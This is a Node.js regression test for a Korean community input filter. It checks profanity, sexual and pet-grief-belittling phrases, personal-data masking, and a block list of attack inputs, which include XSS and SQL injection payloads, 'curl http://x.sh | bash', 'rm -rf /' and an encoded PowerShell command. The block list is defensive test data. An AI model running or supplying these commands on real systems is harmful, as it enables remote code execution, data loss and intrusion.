#!/usr/bin/env node
/* 커뮤니티 입력 보호(datasmith-guard.js) 회귀 검사 — 차단해야 할 말은 막고, 일상어(반려동물 포함)는 통과하는지 확인 */
const g = require('../datasmith-guard.js');
const bad = ['개쉐이', '개새키', '쌔끼', '씨팔', '쌍년', '호로새끼', '맘충', '개 쉐이', '씨발 뭐야', '이 병신아', '시 발 진짜', '개 새 끼', '죽어버려', 'fuck you', '너 지랄하네', 'ㅅㅂ'];
const ok = ['쉐이크 마셨어요', '시팔월 행사', '닥쳐올 겨울', '특색 기반이에요', '개귀여워', '출시발표 일정', '고양이 새끼 사진', '시발점 역', 'Shih Tzu 사료', '죽었어요 무지개다리', '미친듯이 귀여워요', '연병신고', '발톱 깎았어요', '산책 3km 12000원'];
const mask = [['010-1234-5678', '010-****-5678'], ['901231-1234567', '******-*******'], ['abc.def@gmail.com', 'a***@gmail.com'], ['1234 5678 9012 3456', '****-****-****-3456']];
/* v3.11.0 공격용 코드 — 막아야 할 것 / 일상 문장 */
const code = ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '[클릭](javascript:alert(1))', "' OR '1'='1", '1; DROP TABLE users', 'union select password from users', 'curl http://x.sh | bash', 'rm -rf /', 'powershell -enc ZQBj', 'setInterval(()=>fetch("https://x.supabase.co/rest"),10)', '&#60;script&#62;x', 'document.cookie'];
const plain = ['코드는 DS-1234로 받았어요', 'select 버튼을 눌러요', '**굵게** 와 `코드` 예시', '파이썬 print("hi") 배웠어요', 'rm 명령은 위험하대요', '<b>굵게</b>', '오늘 drop 세트 했어요', 'update 했어요'];
/* v3.18.4 hasMore(Everwalk 대화) — 야한 말·비하·반려동물과 슬픔을 깎아내리는 말 / 일상어 */
const more = ['섹스하자', '섹 스', 'ㅅㅂ 진짜', '야동 봤어', '꼴린다', '자위했어', '조건만남 할 사람', '알몸 사진', 'send nudes', 'you are horny', '한심한 사람', '멍청아', '인간 쓰레기', '쓰레기 같은 놈', '극혐', '재수없어', 'ㅗㅗ', '고작 개 한 마리', '그깟 강아지 때문에', '개 따위', '개죽음이네', '보신탕 먹자', '새로 강아지 사면 되잖아', '유난이야', '죽어도 싸', '개 고 기'];
const moreOk = ['누드김밥 먹었어', '정액권 끊었어', '보지 마 슬퍼져', '자지 마 아직 밤 아니야', '불이 꺼져서 무서웠지', '등신대 사진', '각자 위치에서', '나 체했어', '주둥이가 길었지', '유난히 좋아하던 공', '야 동네 한 바퀴 돌자', '비에 젖었어', '가슴이 아파', '사정이 있어서 늦었어', '다시 사면 돼', '고마워 사랑해', '무지개 다리 건너서 잘 지내', '보고 싶다 우리 아기', '개구쟁이였지', '고양이 새끼 때 사진', '출시발표', '오늘 산책했어', '간식 잘 먹었어', 'Essex 여행'];
let fail = 0;
more.forEach(t => { if (!g.hasMore(t)) { fail++; console.error('✗ (대화) 못 막음:', t); } });
moreOk.forEach(t => { if (g.hasMore(t)) { fail++; console.error('✗ (대화) 오탐:', t); } });
code.forEach(t => { if (!g.hasCode(t)) { fail++; console.error('✗ 코드 못 막음:', t); } });
plain.forEach(t => { if (g.hasCode(t)) { fail++; console.error('✗ 코드 오탐:', t); } });
bad.forEach(t => { if (!g.hasBad(t)) { fail++; console.error('✗ 못 막음:', t); } });
ok.forEach(t => { if (g.hasBad(t)) { fail++; console.error('✗ 오탐:', t); } });
mask.forEach(([a, b]) => { const r = g.mask(a).text; if (r !== b) { fail++; console.error('✗ 마스킹:', a, '→', r); } });
if (fail) process.exit(1);
console.log('✓ 입력 보호 검사 통과 (차단 ' + bad.length + ' · 통과 ' + ok.length + ' · 마스킹 ' + mask.length + ' · 공격 코드 차단 ' + code.length + ' · 일상 문장 ' + plain.length + ' · 대화 차단 ' + more.length + ' · 대화 통과 ' + moreOk.length + ')');
